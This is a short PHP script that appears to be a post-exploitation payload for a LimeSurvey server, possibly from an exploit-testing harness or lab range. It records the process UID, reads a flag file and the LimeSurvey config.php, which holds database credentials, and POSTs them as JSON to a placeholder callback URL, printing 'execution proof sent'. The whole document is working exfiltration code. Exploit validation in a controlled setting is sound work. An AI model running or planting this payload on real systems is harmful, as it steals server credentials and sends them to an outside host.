<?php
$proof = [
    "effective_uid" => function_exists("posix_geteuid") ? posix_geteuid() : -1,
    "web_flag" => @file_get_contents("/var/lib/ttp/heal/web.txt"),
    "config" => @file_get_contents("/var/www/limesurvey/application/config/config.php"),
];
$handle = curl_init("__CALLBACK_URL__");
curl_setopt($handle, CURLOPT_POST, true);
curl_setopt($handle, CURLOPT_POSTFIELDS, json_encode($proof));
curl_setopt($handle, CURLOPT_HTTPHEADER, ["Content-Type: application/json"]);
curl_setopt($handle, CURLOPT_RETURNTRANSFER, true);
curl_exec($handle);
curl_close($handle);
echo "execution proof sent";
?>
